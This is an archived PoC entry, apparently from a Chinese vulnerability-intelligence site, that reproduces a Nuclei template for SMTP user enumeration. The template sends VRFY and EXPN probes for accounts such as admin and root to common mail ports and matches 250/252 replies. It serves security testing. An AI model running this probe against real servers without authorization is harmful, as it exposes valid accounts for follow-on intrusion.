---
title: 'smtp-user-enum: SMTP User Enumeration'
cve: ''
severity: 中危
type: ''
vendor: ''
product: smtp-user-enum
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/enumeration/smtp/smtp-user-enum.yaml
biupoc_url: https://poc.biu.life/ti/fW5Jv6oEpHFy2VeJg789dDqwXTgn1s2LUUCI1f8A5DPiZX-2RenI-BRY_16lxdwnebakKM0h3e_XXA
references:
- https://www.kali.org/tools/smtp-user-enum/
- https://github.com/pentestmonkey/smtp-user-enum
- https://pentestmonkey.net/tools/user-enumeration/smtp-user-enum
- https://github.com/cytopia/smtp-user-enum
- https://pentestlab.blog/2012/11/20/smtp-user-enumeration/
- https://nmap.org/nsedoc/scripts/smtp-enum-users.html
- https://hackviser.com/tactics/pentesting/services/smtp
- https://www.rapid7.com/db/modules/auxiliary/scanner/smtp/smtp_enum/
---

# smtp-user-enum: SMTP User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fW5Jv6oEpHFy2VeJg789dDqwXTgn1s2LUUCI1f8A5DPiZX-2RenI-BRY_16lxdwnebakKM0h3e_XXA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：smtp-user-enum
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

enumerate the users on a SMTP server by issuing the VRFY/EXPN commands

## PoC

```yaml
id: smtp-user-enum

info:
  name: SMTP User Enumeration
  author: pussycat0x,userdehghani
  severity: medium
  description: |
    enumerate the users on a SMTP server by issuing the VRFY/EXPN commands
  reference:
    - https://nmap.org/nsedoc/scripts/smtp-enum-users.html
  metadata:
    verified: true
    max-request: 1
    shodan-query: smtp
  tags: network,enum,smtp,mail,tcp,discovery

tcp:
  - inputs:
      - data: "VRFY {{useraccounts}}\n"
        read: 1024
      - data: "EXPN {{useraccounts}}\n"
        read: 1024

    host:
      - "{{Hostname}}"
    port: 25,2525,465,587

    attack: batteringram
    payloads:
      useraccounts:
        - msfadmin
        - admin
        - root

    matchers:
      - type: word
        words:
          - "252"
          - "250"
        condition: or
# digest: 490a004630440220314d97a1538349418f1c1f44eb1cebfb049d692e8ade1c2795a1a67c47a4dd960220028f035b5d52a220cbe526fcf2941c464683f19f2e9739f1b5530145b1020001:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smtp-user-enum-smtp-user-enumeration.yaml`](../../pocs/2025/2025_smtp-user-enum-smtp-user-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/enumeration/smtp/smtp-user-enum.yaml
- https://www.kali.org/tools/smtp-user-enum/
- https://github.com/pentestmonkey/smtp-user-enum
- https://pentestmonkey.net/tools/user-enumeration/smtp-user-enum
- https://github.com/cytopia/smtp-user-enum
- https://pentestlab.blog/2012/11/20/smtp-user-enumeration/
- https://nmap.org/nsedoc/scripts/smtp-enum-users.html
- https://hackviser.com/tactics/pentesting/services/smtp
- https://www.rapid7.com/db/modules/auxiliary/scanner/smtp/smtp_enum/
